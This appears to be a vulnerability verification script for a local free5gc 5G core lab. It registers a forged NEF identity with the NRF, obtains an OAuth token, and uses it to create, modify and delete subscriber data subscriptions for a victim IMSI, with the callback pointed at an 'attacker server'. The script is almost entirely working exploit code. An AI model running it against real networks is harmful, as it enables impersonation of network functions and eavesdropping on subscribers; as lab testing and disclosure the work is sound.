#!/usr/bin/env bash
# =============================================================================
#  test_udm_overauth.sh
#  UDM nudm-sdm Over-Authorization Vulnerability Verification Script
#  Applicable Environment: free5gc-compose Local Lab Environment
# =============================================================================

set -euo pipefail

# ── Color Output ──────────────────────────────────────────────────────────────
RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
CYAN='\033[0;36m'; BOLD='\033[1m'; NC='\033[0m'

info()    { echo -e "${CYAN}[INFO]${NC}  $*"; }
ok()      { echo -e "${GREEN}[PASS]${NC}  $*"; }
warn()    { echo -e "${YELLOW}[WARN]${NC}  $*"; }
fail()    { echo -e "${RED}[FAIL]${NC}  $*"; }
section() { echo -e "\n${BOLD}━━━  $*  ━━━${NC}"; }

# ── Configuration Section (Can be modified based on actual environment) ───────
NRF_CONTAINER="${NRF_CONTAINER:-nrf}"
UDM_CONTAINER="${UDM_CONTAINER:-udm}"
VICTIM_IMSI="${VICTIM_IMSI:-imsi-208930000000003}"
FAKE_NF_ID="${FAKE_NF_ID:-b84c4f0a-6010-4972-8480-e44e625b9ee3}"
CALLBACK_URL="${CALLBACK_URL:-http://127.0.0.1:9999/sdm-cb}"

# ── Auto-fetch Container IP ──────────────────────────────────────────────────
get_container_ip() {
    local name="$1"
    docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' "$name" 2>/dev/null \
        | head -n1
}

# ── HTTP Status Code Extraction ──────────────────────────────────────────────
http_status() {
    # Extract the first line HTTP status code from curl -i output
    echo "$1" | grep -m1 "^HTTP/" | awk '{print $2}'
}

# ── Main Program ────────────────────────────────────────────────────────────
main() {
    section "Environment Setup"

    # Check docker / curl
    for cmd in docker curl python3; do
        if ! command -v "$cmd" &>/dev/null; then
            fail "Command not found: $cmd, please install it first"
            exit 1
        fi
    done
    ok "docker / curl / python3 are all installed"

    # Get IP
    info "Retrieving container IP addresses..."
    NRF_IP=$(get_container_ip "$NRF_CONTAINER")
    UDM_IP=$(get_container_ip "$UDM_CONTAINER")

    if [[ -z "$NRF_IP" || -z "$UDM_IP" ]]; then
        fail "Unable to retrieve container IP, please verify container names"
        info "Currently running containers:"
        docker compose ps --format "table {{.Name}}\t{{.Status}}" 2>/dev/null || docker ps --format "table {{.Names}}\t{{.Status}}"
        info "Please modify the NRF_CONTAINER / UDM_CONTAINER variables at the top of the script and try again"
        exit 1
    fi

    ok "NRF IP: $NRF_IP"
    ok "UDM IP: $UDM_IP"
    echo ""

    # ── Step 1: Baseline Verification (should be blocked without token) ──────
    section "Step 1: Baseline Verification (should return 401 without token)"
    info "Sending POST request to UDM without Authorization header..."

    RESP=$(curl -si -X POST "http://${UDM_IP}:8000/nudm-sdm/v2/${VICTIM_IMSI}/sdm-subscriptions" \
        -H 'Content-Type: application/json' \
        --data "{
            \"nfInstanceId\":\"${FAKE_NF_ID}\",
            \"callbackReference\":\"${CALLBACK_URL}\",
            \"monitoredResourceUris\":[\"/nudm-sdm/v2/${VICTIM_IMSI}/am-data\"]
        }" 2>&1 || true)

    STATUS=$(http_status "$RESP")
    if [[ "$STATUS" == "401" ]]; then
        ok "Received $STATUS → OAuth middleware is working properly, vulnerability test can proceed"
    elif [[ "$STATUS" == "201" || "$STATUS" == "200" ]]; then
        warn "Received $STATUS → OAuth may not be enabled, subsequent steps may succeed directly"
        warn "Please verify if your free5gc version supports OAuth (v3.3.0+)"
    else
        warn "Received $STATUS (unexpected), continuing..."
    fi

    # ── Step 2: Forge NEF Identity to NRF ─────────────────────────────────────
    section "Step 2: Forge NEF Identity to NRF"
    info "PUT fake NEF to NRF (UUID: ${FAKE_NF_ID})..."

    RESP=$(curl -si -X PUT "http://${NRF_IP}:8000/nnrf-nfm/v1/nf-instances/${FAKE_NF_ID}" \
        -H 'Content-Type: application/json' \
        --data "{
            \"nfInstanceId\":\"${FAKE_NF_ID}\",
            \"nfType\":\"NEF\",
            \"nfStatus\":\"REGISTERED\"
        }" 2>&1 || true)

    STATUS=$(http_status "$RESP")
    if [[ "$STATUS" == "201" || "$STATUS" == "200" ]]; then
        ok "Received $STATUS → Fake NEF identity successfully injected into NRF (NRF did not verify identity authenticity)"
    else
        fail "Received $STATUS → NRF rejected the forged identity, vulnerability may be patched at this step"
        echo "Response content:"
        echo "$RESP" | tail -5
        exit 1
    fi

    # ── Step 3: Obtain JWT Token ────────────────────────────────────────────
    section "Step 3: Request JWT with nudm-sdm scope using fake NEF identity"
    info "Requesting token from NRF OAuth endpoint..."

    TOKEN_RESP=$(curl -sS -X POST "http://${NRF_IP}:8000/oauth2/token" \
        -H 'Content-Type: application/x-www-form-urlencoded' \
        --data "grant_type=client_credentials&nfType=NEF&nfInstanceId=${FAKE_NF_ID}&targetNfType=UDM&scope=nudm-sdm" 2>&1 || true)

    TOKEN=$(echo "$TOKEN_RESP" | python3 -c "
import sys, json
try:
    d = json.load(sys.stdin)
    print(d.get('access_token', ''))
except:
    print('')
" 2>/dev/null || true)

    if [[ -z "$TOKEN" ]]; then
        fail "Unable to obtain token, response content:"
        echo "$TOKEN_RESP"
        exit 1
    fi

    ok "Successfully obtained JWT Token"
    info "Token first 60 characters: ${TOKEN:0:60}..."

    # ── Step 4: Create Malicious Subscription ──────────────────────────────
    section "Step 4: Create malicious SDM subscription for victim using NEF Token"
    info "IMSI: ${VICTIM_IMSI}"
    info "Callback pointing to attacker server: ${CALLBACK_URL}"

    RESP=$(curl -si -X POST "http://${UDM_IP}:8000/nudm-sdm/v2/${VICTIM_IMSI}/sdm-subscriptions" \
        -H 'Content-Type: application/json' \
        -H "Authorization: Bearer ${TOKEN}" \
        --data "{
            \"nfInstanceId\":\"${FAKE_NF_ID}\",
            \"callbackReference\":\"${CALLBACK_URL}\",
            \"monitoredResourceUris\":[\"/nudm-sdm/v2/${VICTIM_IMSI}/am-data\"]
        }" 2>&1 || true)

    STATUS=$(http_status "$RESP")
    BODY=$(echo "$RESP" | tail -5)

    if [[ "$STATUS" == "201" ]]; then
        ok "Received $STATUS → Vulnerability confirmed: UDM allows NEF to create arbitrary user subscriptions"

        # Extract subscriptionId
        SUB_ID=$(echo "$RESP" | python3 -c "
import sys, json, re
body = sys.stdin.read()
# Try to extract from JSON body
m = re.search(r'\"subscriptionId\"\s*:\s*\"?(\w+)\"?', body)
print(m.group(1) if m else '')
" 2>/dev/null || true)

        if [[ -n "$SUB_ID" ]]; then
            ok "Obtained subscriptionId: ${SUB_ID}"
        else
            warn "Unable to auto-extract subscriptionId, please manually confirm from the following response:"
            echo "$BODY"
            read -rp "Please enter subscriptionId: " SUB_ID
        fi
    else
        warn "Received $STATUS → UDM rejected the request (vulnerability may be patched)"
        echo "Response: $BODY"
        exit 0
    fi

    # ── Step 5: Modify Subscription ───────────────────────────────────────
    section "Step 5: Modify victim subscription (PATCH)"
    info "Modifying monitored resources of subscriptionId=${SUB_ID} to nssai..."

    RESP=$(curl -si -X PATCH "http://${UDM_IP}:8000/nudm-sdm/v2/${VICTIM_IMSI}/sdm-subscriptions/${SUB_ID}" \
        -H 'Content-Type: application/json' \
        -H "Authorization: Bearer ${TOKEN}" \
        --data "{
            \"monitoredResourceUris\":[\"/nudm-sdm/v2/${VICTIM_IMSI}/nssai\"]
        }" 2>&1 || true)

    STATUS=$(http_status "$RESP")
    if [[ "$STATUS" == "200" ]]; then
        ok "Received $STATUS → Vulnerability confirmed: Successfully modified arbitrary user subscription content"
    else
        warn "PATCH response: $STATUS (expected 200)"
        echo "$RESP" | tail -3
    fi

    # ── Step 6: Delete Subscription ───────────────────────────────────────
    section "Step 6: Delete victim subscription (DELETE)"
    info "Deleting subscriptionId=${SUB_ID}..."

    RESP=$(curl -si -X DELETE "http://${UDM_IP}:8000/nudm-sdm/v2/${VICTIM_IMSI}/sdm-subscriptions/${SUB_ID}" \
        -H "Authorization: Bearer ${TOKEN}" 2>&1 || true)

    STATUS=$(http_status "$RESP")
    if [[ "$STATUS" == "204" ]]; then
        ok "Received $STATUS → Deletion successful"

        # Verify deletion is effective
        info "DELETE again to confirm data has been removed from UDR..."
        RESP2=$(curl -si -X DELETE "http://${UDM_IP}:8000/nudm-sdm/v2/${VICTIM_IMSI}/sdm-subscriptions/${SUB_ID}" \
            -H "Authorization: Bearer ${TOKEN}" 2>&1 || true)
        STATUS2=$(http_status "$RESP2")
        if [[ "$STATUS2" == "404" ]]; then
            ok "Received $STATUS2 → Confirmed subscription has been completely deleted from backend UDR database"
        else
            warn "Second DELETE response $STATUS2 (expected 404)"
        fi
    else
        warn "DELETE response: $STATUS (expected 204)"
        echo "$RESP" | tail -3
    fi

    # ── Test Results Summary ──────────────────────────────────────────────
    section "Test Results Summary"
    echo ""
    echo -e "  ${BOLD}Vulnerability Name${NC}: UDM nudm-sdm Over-Authorization"
    echo -e "  ${BOLD}Impact${NC}:"
    echo    "    ✗ Can Create / Modify / Delete subscriptions for arbitrary IMSI"
    echo    "    ✗ Can point callback to attacker server, eavesdrop on user status notifications"
    echo ""
}

main "$@"